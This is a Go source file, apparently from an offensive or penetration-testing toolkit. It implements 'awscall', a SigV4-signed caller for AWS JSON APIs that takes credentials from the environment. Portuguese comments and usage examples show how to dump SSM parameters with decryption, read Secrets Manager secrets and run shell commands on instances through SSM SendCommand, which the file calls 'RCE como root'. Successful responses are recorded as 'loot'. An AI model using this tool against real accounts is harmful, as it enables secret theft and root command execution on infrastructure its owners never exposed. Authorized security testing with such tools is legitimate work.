package main

import (
	"bytes"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/hex"
	"flag"
	"fmt"
	"io"
	"net/http"
	"os"
	"sort"
	"strings"
	"time"
)

func hmacSHA256(k []byte, s string) []byte {
	h := hmac.New(sha256.New, k)
	h.Write([]byte(s))
	return h.Sum(nil)
}
func sha256hex(b []byte) string { s := sha256.Sum256(b); return hex.EncodeToString(s[:]) }

func main() {
	var (
		region  = flag.String("region", env("AWS_DEFAULT_REGION", "us-east-1"), "região")
		service = flag.String("service", "", "serviço (ssm, secretsmanager, ...)")
		target  = flag.String("target", "", "X-Amz-Target (ex.: AmazonSSM.GetParametersByPath)")
		body    = flag.String("body", "{}", "corpo JSON")
		jsonVer = flag.String("jsonver", "1.1", "versão do protocolo JSON (1.0|1.1)")
		host    = flag.String("host", "", "host alternativo (padrão: <service>.<region>.amazonaws.com)")
		key     = flag.String("key", os.Getenv("AWS_ACCESS_KEY_ID"), "access key id")
		secret  = flag.String("secret", os.Getenv("AWS_SECRET_ACCESS_KEY"), "secret access key")
		token   = flag.String("token", os.Getenv("AWS_SESSION_TOKEN"), "session token")
		_       = func() bool {
			flag.BoolVar(&jsonOut, "json", false, "NDJSON em stdout (ver ../EVENTOS.md)")
			return true
		}()
	)
	flag.Usage = usage
	flag.Parse()
	jsonBegin(os.Args[1:])
	if *service == "" || *target == "" {
		jsonEnd(false, "-service e -target são obrigatórios")
		usage()
		os.Exit(2)
	}
	if *key == "" || *secret == "" {
		jsonEnd(false, "faltam credenciais AWS")
		fmt.Fprintln(os.Stderr, "awscall: faltam credenciais AWS")
		os.Exit(2)
	}
	h := *host
	if h == "" {
		h = *service + "." + *region + ".amazonaws.com"
	}
	payload := []byte(*body)
	req, _ := http.NewRequest("POST", "https://"+h+"/", bytes.NewReader(payload))
	req.Header.Set("Content-Type", "application/x-amz-json-"+*jsonVer)
	req.Header.Set("X-Amz-Target", *target)
	sign(req, payload, *key, *secret, *token, *region, *service, h)

	resp, err := (&http.Client{Timeout: 30 * time.Second}).Do(req)
	if err != nil {
		jsonEnd(false, err.Error())
		fmt.Fprintln(os.Stderr, "awscall:", err)
		os.Exit(1)
	}
	defer resp.Body.Close()
	out, _ := io.ReadAll(resp.Body)
	if !jsonOut {
		fmt.Printf("HTTP %d\n%s\n", resp.StatusCode, string(out))
	}
	amostra := string(out)
	if len(amostra) > 2000 {
		amostra = amostra[:2000]
	}
	if resp.StatusCode/100 != 2 {
		emit("log", ev{"msg": fmt.Sprintf("%s devolveu HTTP %d: %s", *target, resp.StatusCode, amostra), "lvl": "warn"})
		jsonEnd(false, fmt.Sprintf("HTTP %d", resp.StatusCode))
		os.Exit(1)
	}
	emit("loot", ev{"key": *service + ":" + *target, "bytes": len(out), "preview": amostra})
	emit("finding", ev{"ftype": "aws-permissao-confirmada", "sev": "high",
		"title":  "a credencial AWS pode chamar " + *target,
		"detail": fmt.Sprintf("%s respondeu HTTP %d com %d bytes", *target, resp.StatusCode, len(out)),
		"alvo":   *key})
	jsonEnd(true, "")
}

func sign(req *http.Request, payload []byte, key, secret, token, region, service, host string) {
	now := time.Now().UTC()
	amzDate := now.Format("20060102T150405Z")
	dateStamp := now.Format("20060102")
	ph := sha256hex(payload)
	req.Header.Set("Host", host)
	req.Header.Set("X-Amz-Date", amzDate)
	req.Header.Set("X-Amz-Content-Sha256", ph)
	if token != "" {
		req.Header.Set("X-Amz-Security-Token", token)
	}
	var names []string
	vals := map[string]string{"host": host}
	for k, v := range req.Header {
		lk := strings.ToLower(k)
		if lk == "authorization" || lk == "content-length" || lk == "user-agent" {
			continue
		}
		if lk != "host" {
			names = append(names, lk)
		}
		vals[lk] = strings.TrimSpace(strings.Join(v, ","))
	}
	names = append(names, "host")
	sort.Strings(names)
	var ch strings.Builder
	for _, n := range names {
		ch.WriteString(n + ":" + vals[n] + "\n")
	}
	signed := strings.Join(names, ";")
	canonical := strings.Join([]string{"POST", "/", "", ch.String(), signed, ph}, "\n")
	scope := dateStamp + "/" + region + "/" + service + "/aws4_request"
	sts := strings.Join([]string{"AWS4-HMAC-SHA256", amzDate, scope, sha256hex([]byte(canonical))}, "\n")
	k := hmacSHA256([]byte("AWS4"+secret), dateStamp)
	k = hmacSHA256(k, region)
	k = hmacSHA256(k, service)
	k = hmacSHA256(k, "aws4_request")
	sig := hex.EncodeToString(hmacSHA256(k, sts))
	req.Header.Set("Authorization", fmt.Sprintf("AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s", key, scope, signed, sig))
}

func env(k, def string) string {
	if v := os.Getenv(k); v != "" {
		return v
	}
	return def
}

func usage() {
	fmt.Fprint(os.Stderr, `awscall — chamador genérico de APIs AWS JSON assinado com SigV4

USO
  awscall -service <svc> -target <X-Amz-Target> [-body '<json>'] [-region r]

EXEMPLOS
  # SSM Parameter Store — listar parâmetros sob um caminho
  awscall -service ssm -target AmazonSSM.GetParametersByPath \
          -body '{"Path":"/","Recursive":true,"WithDecryption":true,"MaxResults":10}'
  # Secrets Manager — listar e ler segredos
  awscall -service secretsmanager -target secretsmanager.ListSecrets -body '{}'
  awscall -service secretsmanager -target secretsmanager.GetSecretValue -body '{"SecretId":"minio"}'
  # SSM — rodar comando na instância (RCE como root)
  awscall -service ssm -target AmazonSSM.SendCommand \
          -body '{"DocumentName":"AWS-RunShellScript","InstanceIds":["i-..."],"Parameters":{"commands":["id"]}}'

SAÍDA
  -json   NDJSON em stdout (ver ../EVENTOS.md): loot com a resposta e finding da permissão
`)
}
